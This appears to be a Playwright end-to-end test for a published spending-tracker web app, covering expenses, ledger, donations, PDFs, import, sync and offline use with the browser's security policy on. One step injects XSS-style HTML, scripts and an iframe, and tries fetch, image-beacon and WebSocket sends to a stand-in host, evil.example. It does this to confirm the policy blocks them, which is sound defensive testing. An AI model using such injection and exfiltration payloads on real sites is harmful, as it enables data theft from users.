"""The app exactly as it is published (dist/My Spending), with the browser's security policy switched on.
Everything is done with taps. One blocked file, script or connection makes this test fail. Sample data only."""
import os
HERE = os.path.dirname(os.path.abspath(__file__))   # this folder
ROOT = os.path.dirname(HERE)                         # the project folder
import asyncio, base64, functools, http.server, json, threading
from playwright.async_api import async_playwright
exec(open(HERE + '/test2.py').read().split("async def main():")[0])
APP = ROOT + '/dist/My Spending'
FX = {"parallel": {"buy": 1680, "sell": 1685, "publishedAt": "2026-12-17T20:11:36.000Z"}, "official": {"cbi": 1310}}
class Quiet(http.server.SimpleHTTPRequestHandler):
    extensions_map = {**http.server.SimpleHTTPRequestHandler.extensions_map, '.mjs': 'text/javascript', '.webmanifest': 'application/manifest+json', '.woff2': 'font/woff2'}
    def end_headers(self): self.send_header('Cache-Control', 'no-cache'); super().end_headers()
    def log_message(self, *a): pass
srv = http.server.ThreadingHTTPServer(('127.0.0.1', 0), functools.partial(Quiet, directory=APP)); threading.Thread(target=srv.serve_forever, daemon=True).start()
URL = f'http://127.0.0.1:{srv.server_port}/'
WATCH = "window.__csp = []; addEventListener('securitypolicyviolation', e => window.__csp.push([e.effectiveDirective, e.blockedURI, e.sourceFile, e.lineNumber].join(' ')));"
async def until(pg, js, timeout=5000):      # wait_for_function needs eval, which the policy forbids: ask again and again instead
    for _ in range(timeout // 50):
        if await pg.evaluate(js): return
        await pg.wait_for_timeout(50)
    raise TimeoutError(js)
async def wait_sheet_gone(pg): await until(pg, "!document.querySelector('#layer .sheet')")
async def wait_pdf(pg, timeout=40000):
    await pg.wait_for_selector('[data-act="pdfShare"]', timeout=timeout); await pg.click('[data-act="pdfShare"]'); await until(pg, "window.__shared.length > 0", 10000)
    s = await shared(pg); return s[0]['name'], base64.b64decode(s[0]['b64'])
async def data(pg): return json.loads(await pg.evaluate("localStorage.getItem('myspending.data.v1')"))
async def phone(b, w=390, h=844, share=True):
    ctx = await b.new_context(viewport={'width': w, 'height': h}, device_scale_factor=2, is_mobile=True, has_touch=True, user_agent=UA, timezone_id='Africa/Cairo', locale='en-US')      # the policy stays on
    for s in (STANDALONE, SHARE if share else 'delete Navigator.prototype.share; delete Navigator.prototype.canShare;', WATCH): await ctx.add_init_script(s)
    ok = {'access-control-allow-origin': '*'}
    async def rates(r): await r.fulfill(status=200, content_type='application/json', body=json.dumps(RATES), headers=ok)
    async def fx(r): await r.fulfill(status=200, content_type='application/json', body=json.dumps(FX), headers=ok)
    await ctx.route('https://cdn.jsdelivr.net/**', rates); await ctx.route('https://latest.currency-api.pages.dev/**', rates); await ctx.route('https://open.er-api.com/**', rates)
    await ctx.route('https://iraqsm.com/**', fx); await ctx.route('https://api.github.com/**', gh.handle)
    pg = await ctx.new_page(); logs = []
    pg.on('console', lambda m: logs.append(m.text) if m.type in ('error', 'warning') else None); pg.on('pageerror', lambda e: logs.append('PAGEERROR ' + str(e)))
    return ctx, pg, logs
async def clean(pg, logs, where):
    v = await pg.evaluate("window.__csp.splice(0)"); bad = v + [x for x in logs if 'Failed to load resource' not in x and 'preload' not in x]; logs.clear()
    check(not bad, f'{where}: nothing blocked, no errors' + (f' -> {bad[:3]}' if bad else ''))
async def main():
    make_files()
    async with async_playwright() as p:
        b = await p.chromium.launch(executable_path='/usr/bin/google-chrome')
        gh.reset(); ctx, pg, logs = await phone(b)
        print('1. First start')
        await pg.goto(URL); await pg.wait_for_selector('.ob')
        check(await pg.evaluate("typeof window.__ms") == 'undefined', 'no test door in the published app')
        await pg.click('[data-act="obGo"]'); await pg.wait_for_selector('.deck, .wst'); await clean(pg, logs, 'start')
        print('2. Spending')
        await add_expense(pg, '250', 'groceries', 'Carrefour')
        await pg.click('.tb-add'); await pg.wait_for_selector('.sheet.full.shown'); await pg.click('.cur-chip'); await pg.click('.cur-list [data-code="USD"]'); await pg.wait_for_timeout(500)
        await keypad(pg, '10'); await pg.click('.ag[data-cat="coffee"]'); await pg.click('#saveBtn'); await wait_sheet_gone(pg)
        d = await data(pg); i = d['periods'][0]['items']
        check(len(i) == 2 and {x['amt'] for x in i} == {25000, 54238}, f'two expenses, one in USD ({[x["amt"] for x in i]})')
        await clean(pg, logs, 'expenses')
        print('3. Ledger')
        async def deck(k):
            if await pg.locator('.deck-dots').count(): await pg.click(f'.deck-dots [data-v="{k}"]')
            elif await pg.locator(f'.pk[data-v="{k}"]').count(): await pg.click(f'.pk[data-v="{k}"]', position={'x': 60, 'y': 20})      # else it is in front already
            await pg.wait_for_timeout(700)
        await deck('ledger'); await pg.click('header [data-act="newBook"]'); await pg.wait_for_selector('#bookName'); await pg.fill('#bookName', 'Ahmed'); await pg.click('[data-act="saveBook"]'); await wait_sheet_gone(pg)
        await pg.click('[data-act="openBook"]'); await pg.wait_for_timeout(300); await pg.click('.lg-add [data-dir="out"]'); await pg.wait_for_selector('#dbtAmt'); await pg.fill('#dbtAmt', '1000'); await pg.fill('#dbtNote', 'Trip'); await pg.click('#dbtSave'); await wait_sheet_gone(pg)
        d = await data(pg); check(len(d['ledger']['entries']) == 1 and 'Trip' in await pg.inner_text('#view'), 'a book and a debt')
        await clean(pg, logs, 'ledger'); await tab(pg, 'home')
        print('4. My Donation')
        await deck('donate'); await pg.click('[data-act="donStart"]'); await pg.wait_for_timeout(300)
        await pg.click('.tb-add'); await pg.wait_for_selector('.sheet.full.shown'); await keypad(pg, '1000'); await pg.fill('#note', 'Food boxes'); await pg.click('#saveBtn'); await wait_sheet_gone(pg)
        d = await data(pg); x = d['don']['periods'][0]['items'][0]
        check(x['amt'] == 100000 and round(x['fx']['usd'], 2) == 18.44 and round(x['fx']['iqd']) == 31021, f'a donation with its USD and IQD ({x["fx"]["usd"]}, {x["fx"]["iqd"]})')
        await pg.click('.dnc[data-act="donCard"]'); await pg.wait_for_timeout(300); await clean(pg, logs, 'donation')
        print('5. PDF reports')
        await pg.click('.nb [data-act="pdf"]'); name, pdf = await wait_pdf(pg); n, text = pdf_info(pdf, 'prod-donation.pdf')
        check(n >= 1 and 'Food boxes' in text, f'{name} ({n} pages)')
        await pg.click('.sheet [data-act="close"]'); await wait_sheet_gone(pg); await tab(pg, 'home'); await deck('spend')
        await pg.click('.mc[data-act="openPeriod"]'); await pg.click('[data-act="pdf"][data-id]'); name, pdf = await wait_pdf(pg); n, text = pdf_info(pdf, 'prod-spending.pdf')
        check(n >= 1 and 'Groceries' in text, f'{name} ({n} pages)')
        await pg.click('.sheet [data-act="close"]'); await wait_sheet_gone(pg); await clean(pg, logs, 'PDF')
        print('6. Import from CSV and PDF')
        await tab(pg, 'settings'); await pg.click('[data-act="importer"]')
        for f, wait in (('bank-export.csv', 10000), ('old-app-report.pdf', 40000)):
            before = sum(len(q['items']) for q in (await data(pg))['periods'])
            await pick_file(pg, '[data-act="importPick"]', HERE + '/files/' + f); await pg.wait_for_selector('[data-act="importGo"]', timeout=wait); await pg.click('[data-act="importGo"]'); await pg.wait_for_timeout(900)
            after = sum(len(q['items']) for q in (await data(pg))['periods']); check(after > before, f'{f}: {after - before} expenses')
            await tab(pg, 'settings'); await pg.click('[data-act="importer"]')
        await clean(pg, logs, 'import')
        print('7. Every page, every theme')
        await tab(pg, 'periods'); await tab(pg, 'insights')
        for sel in await pg.evaluate("[...document.querySelectorAll('#view [data-act]')].filter(e => ['insMode', 'insTab', 'insPrev', 'insNext'].includes(e.dataset.act)).map(e => `[data-act=\"${e.dataset.act}\"]`)"):
            await pg.locator(sel).first.click(); await pg.wait_for_timeout(80)
        for a in ['cardColor', 'ledgerColor', 'donColor', 'themes', 'categories', 'favorites', 'rates', 'help', 'goBackup']:
            await tab(pg, 'settings')
            if await pg.locator(f'#view [data-act="{a}"]').count():
                await pg.locator(f'#view [data-act="{a}"]').first.click(); await pg.wait_for_timeout(250)
                for act in ('setCard', 'setLedgerColor', 'setDonColor', 'setLook', 'setTheme'):
                    for k in range(await pg.locator(f'#view [data-act="{act}"]').count()):
                        e = pg.locator(f'#view [data-act="{act}"]').nth(k)
                        if await e.count(): await e.click(); await pg.wait_for_timeout(40)
        await tab(pg, 'settings')
        for v in ('dark', 'light', 'auto'): await pg.click(f'[data-act="appear"][data-v="{v}"]'); await pg.wait_for_timeout(60)
        await clean(pg, logs, 'pages and themes')
        print('8. GitHub sync')
        await pg.click('[data-act="github"]'); await pg.fill('#ghTok', 'github_pat_TEST123'); await pg.click('[data-act="ghConnect"]'); await until(pg, "document.querySelector('#toast').textContent.includes('GitHub sync is on')", 8000)
        check(gh.content and len(json.loads(gh.content)['data']['don']['periods']) == 1, 'connected; donations are in the synced file too'); await clean(pg, logs, 'sync')
        print('9. Offline')
        await until(pg, "!!navigator.serviceWorker.controller", 20000); await pg.wait_for_timeout(500); mine = await data(pg)
        await ctx.set_offline(True); await pg.reload(); await pg.wait_for_selector('#tabbar .tab', timeout=15000); await pg.wait_for_timeout(2500)
        await tab(pg, 'home'); await deck('spend'); await add_expense(pg, '30', 'coffee', 'Offline')
        now2 = await data(pg); n0, n1 = (sum(len(q['items']) for q in x['periods']) for x in (mine, now2))
        check(n1 == n0 + 1, 'it opens and saves without internet')
        logs[:] = [x for x in logs if 'ERR_INTERNET_DISCONNECTED' not in x]; await clean(pg, logs, 'offline'); await ctx.set_offline(False)
        print('10. The second wall: what if an attack got into the page anyway?')
        await pg.evaluate("""(() => { window.__hit = []; const v = document.getElementById('view');
          v.insertAdjacentHTML('beforeend', '<img src="nothing.png" onerror="window.__hit.push(\\'img\\')"><svg onload="window.__hit.push(\\'svg\\')"></svg><a id="jsl" href="javascript:window.__hit.push(\\'link\\')">x</a><button id="oc" onclick="window.__hit.push(\\'click\\')">y</button>');
          const s = document.createElement('script'); s.textContent = "window.__hit.push('inline')"; document.body.append(s);
          const r = document.createElement('script'); r.src = 'https://evil.example/x.js'; document.body.append(r);
          const f = document.createElement('iframe'); f.src = 'https://evil.example/'; document.body.append(f);
          document.getElementById('jsl').click(); document.getElementById('oc').click(); })()""")
        await pg.wait_for_timeout(600); check(await pg.evaluate("window.__hit") == [], 'added scripts, links and buttons with code do not run')
        r = await pg.evaluate("""(async () => { const o = {}; for (const u of ['https://evil.example/?t=1', 'https://api.github.com/gists', 'https://api.github.com/graphql', 'https://cdn.jsdelivr.net/gh/x/y@1/z.js', 'https://iraqsm.com/other']) o[u] = await fetch(u, { method: 'POST', body: 'x' }).then(() => 'SENT', () => 'blocked');
          o.beacon = await new Promise(z => { const i = new Image(); i.onload = () => z('SENT'); i.onerror = () => z('blocked'); i.src = 'https://evil.example/p.png?t=1'; });
          try { new WebSocket('wss://evil.example/'); o.ws = 'tried'; } catch (e) { o.ws = 'blocked'; } return o; })()""")
        blocked = await pg.evaluate("window.__csp.splice(0)")
        check(all(v == 'blocked' for k, v in r.items() if k != 'ws') and any('evil.example' in x and 'connect-src' in x for x in blocked), f'and nothing can be sent to another address ({len(blocked)} attempts stopped)')
        await ctx.close()
        print('11. iPad')
        ctx, pg, logs = await phone(b, 1024, 1366); await pg.goto(URL); await pg.wait_for_selector('.ob'); await pg.click('[data-act="obGo"]'); await pg.wait_for_selector('.mc'); await add_expense(pg, '90', 'fuel')
        for t in ('periods', 'insights', 'settings', 'home'): await tab(pg, t)
        await clean(pg, logs, 'iPad'); await ctx.close()
        print('12. A browser that cannot share files: they are downloaded')
        ctx, pg, logs = await phone(b, share=False); await pg.goto(URL); await pg.wait_for_selector('.ob'); await pg.click('[data-act="obGo"]'); await add_expense(pg, '90', 'fuel'); await tab(pg, 'settings')
        async with pg.expect_download(timeout=10000) as dl: await pg.click('[data-act="csv"]')
        f = await dl.value; check('fuel' in open(await f.path(), encoding='utf-8-sig').read().lower(), f.suggested_filename); await clean(pg, logs, 'download'); await ctx.close()
        await b.close()
    srv.shutdown(); print('FAILS:', fails or 'none'); sys.exit(1 if fails else 0)
asyncio.run(main())
